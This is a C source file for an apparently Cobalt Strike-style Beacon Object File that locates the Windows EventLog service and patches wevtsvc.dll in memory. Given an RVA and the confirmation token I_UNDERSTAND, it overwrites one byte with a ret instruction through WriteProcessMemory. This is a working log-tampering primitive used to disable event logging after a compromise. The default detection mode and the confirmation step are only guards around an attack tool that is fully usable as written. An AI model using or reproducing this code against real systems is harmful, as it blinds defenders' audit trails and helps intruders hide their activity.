/*
 * bof-evtxpatch [pid] [rva] [confirm]
 *
 * Event Log (wevtsvc.dll) inspection and guided in-memory patching.
 *
 * Default mode is detection: locate the EventLog service host (or use the
 * supplied pid), find wevtsvc.dll, print its base/size and the process
 * protection.  No code is modified.
 *
 * Patch mode requires an explicit RVA and the literal confirmation token
 * "I_UNDERSTAND":
 *
 *   evtxpatch <pid> 0x12345 I_UNDERSTAND
 *
 * The byte at wevtsvc!base+rva is replaced with C3 (ret).  This is a
 * deliberately narrow, operator-guided primitive: the BOF never guesses a
 * function, never scans for byte patterns to patch, and never touches kernel
 * memory.  Restarting the EventLog service restores the original DLL image.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static DWORD eventlog_pid(void)
{
    SC_HANDLE scm, svc;
    SERVICE_STATUS_PROCESS ssp;
    DWORD needed = 0;

    scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return 0;
    svc = ADVAPI32$OpenServiceA(scm, "EventLog", SERVICE_QUERY_STATUS);
    if (!svc) {
        ADVAPI32$CloseServiceHandle(scm);
        return 0;
    }
    bof_memzero(&ssp, sizeof(ssp));
    if (!ADVAPI32$QueryServiceStatusEx(svc, SC_STATUS_PROCESS_INFO,
                                       (LPBYTE)&ssp, sizeof(ssp), &needed)) {
        ADVAPI32$CloseServiceHandle(svc);
        ADVAPI32$CloseServiceHandle(scm);
        return 0;
    }
    ADVAPI32$CloseServiceHandle(svc);
    ADVAPI32$CloseServiceHandle(scm);
    return ssp.dwProcessId;
}

static ULONGLONG find_module(DWORD pid, const char *want,
                             DWORD *size_out, char *path_out, int pathsz)
{
    HANDLE snap;
    MODULEENTRY32 me;
    ULONGLONG base = 0;

    *size_out = 0;
    path_out[0] = 0;
    snap = KERNEL32$CreateToolhelp32Snapshot(TH32CS_SNAPMODULE |
                                             TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    bof_memzero(&me, sizeof(me));
    me.dwSize = sizeof(me);
    if (KERNEL32$Module32First(snap, &me)) {
        do {
            if (bof_stricmp(me.szModule, want) == 0) {
                base = (ULONGLONG)(ULONG_PTR)me.modBaseAddr;
                *size_out = me.modBaseSize;
                bof_strncpy(path_out, me.szExePath, pathsz);
                break;
            }
        } while (KERNEL32$Module32Next(snap, &me));
    }
    KERNEL32$CloseHandle(snap);
    return base;
}

static unsigned long long parse_hex(const char *s)
{
    unsigned long long v = 0;
    if (!s) return 0;
    if (s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) s += 2;
    while (*s) {
        int d = bof_hexval(*s++);
        if (d < 0) return v;
        v = (v << 4) | (unsigned)d;
    }
    return v;
}

void go(char *args, int alen)
{
    datap parser;
    int pid = 0;
    char *rvaarg = NULL, *confirm = NULL;
    int rlen = 0, clen = 0;
    unsigned long long rva = 0;
    DWORD pidv, size = 0;
    char path[512];
    ULONGLONG base;
    HANDLE hp;
    DWORD prot = 0, ret = 0;

    BeaconDataParse(&parser, args, alen);
    pid = BeaconDataInt(&parser);
    rvaarg = BeaconDataExtract(&parser, &rlen);
    confirm = BeaconDataExtract(&parser, &clen);
    if (rvaarg && rvaarg[0]) rva = parse_hex(rvaarg);
    if (!confirm) confirm = "";

    pidv = (pid > 0) ? (DWORD)pid : eventlog_pid();
    if (!pidv) {
        bof_error_win32("locate EventLog", KERNEL32$GetLastError(),
                        "the EventLog service is not running or not queryable");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "================ Event Log (wevtsvc) ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] EventLog host PID: %lu\n",
                 (unsigned long)pidv);

    base = find_module(pidv, "wevtsvc.dll", &size, path, sizeof(path));
    if (!base) {
        bof_error_win32("find wevtsvc.dll", KERNEL32$GetLastError(),
                        "the EventLog host does not expose its modules; try an elevated context");
        bof_error_num("pid", (unsigned long long)pidv);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[*] wevtsvc.dll base=0x%llx size=0x%lx\n",
                 base, (unsigned long)size);
    if (path[0])
        BeaconPrintf(CALLBACK_OUTPUT, "[*] image: %s\n", path);

    hp = KERNEL32$OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pidv);
    if (hp) {
        ULONG value = 0;
        if (NTDLL$NtQueryInformationProcess(hp, 61, &value, sizeof(value),
                                            &ret) >= 0) {
            prot = value;
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] protection: 0x%02lx (level=%lu signer=%lu)\n",
                         (unsigned long)prot, (unsigned long)(prot & 7),
                         (unsigned long)((prot >> 4) & 0xf));
        }
        KERNEL32$CloseHandle(hp);
    }

    if (!rva) {
        BeaconPrintf(CALLBACK_OUTPUT,
                     "\n[*] detection mode: no bytes were changed\n");
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] guided patch: evtxpatch %lu <rva-hex> I_UNDERSTAND\n",
                     (unsigned long)pidv);
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] the targeted routine must be confirmed against this exact build first\n");
        return;
    }

    if (bof_strcmp(confirm, "I_UNDERSTAND") != 0) {
        bof_error_text("guided patch confirmation",
                       "refusing to patch without the literal token I_UNDERSTAND");
        return;
    }
    if (rva >= size) {
        bof_error_text("guided patch range",
                       "the RVA is outside wevtsvc.dll");
        bof_error_num("rva", rva);
        bof_error_num("module_size", size);
        return;
    }

    hp = KERNEL32$OpenProcess(PROCESS_VM_READ | PROCESS_VM_WRITE |
                              PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION,
                              FALSE, pidv);
    if (!hp) {
        bof_error_win32("OpenProcess(VM_WRITE)", KERNEL32$GetLastError(),
                        "patching needs SYSTEM/admin access to the EventLog host");
        bof_error_num("pid", (unsigned long long)pidv);
        return;
    }

    {
        unsigned char orig = 0;
        unsigned char patch = 0xc3;
        SIZE_T got = 0;
        LPVOID addr = (LPVOID)(ULONG_PTR)(base + rva);
        DWORD old = 0;

        if (!KERNEL32$ReadProcessMemory(hp, addr, &orig, 1, &got) || got != 1) {
            bof_error_win32("ReadProcessMemory", KERNEL32$GetLastError(),
                            "the RVA is not readable in the target");
            KERNEL32$CloseHandle(hp);
            return;
        }
        if (!KERNEL32$VirtualProtectEx(hp, addr, 1, PAGE_EXECUTE_READWRITE, &old)) {
            bof_error_win32("VirtualProtectEx", KERNEL32$GetLastError(),
                            "cannot make the target page writable");
            KERNEL32$CloseHandle(hp);
            return;
        }
        if (!KERNEL32$WriteProcessMemory(hp, addr, &patch, 1, &got) || got != 1) {
            bof_error_win32("WriteProcessMemory", KERNEL32$GetLastError(),
                            "the patch was not applied");
            KERNEL32$VirtualProtectEx(hp, addr, 1, old, &old);
            KERNEL32$CloseHandle(hp);
            return;
        }
        KERNEL32$VirtualProtectEx(hp, addr, 1, old, &old);
        KERNEL32$FlushInstructionCache(hp, addr, 1);

        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] patched wevtsvc+0x%llx: 0x%02x -> 0xc3\n",
                     rva, (unsigned)orig);
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[!] restart the EventLog service to restore the original image\n");
    }
    KERNEL32$CloseHandle(hp);
}
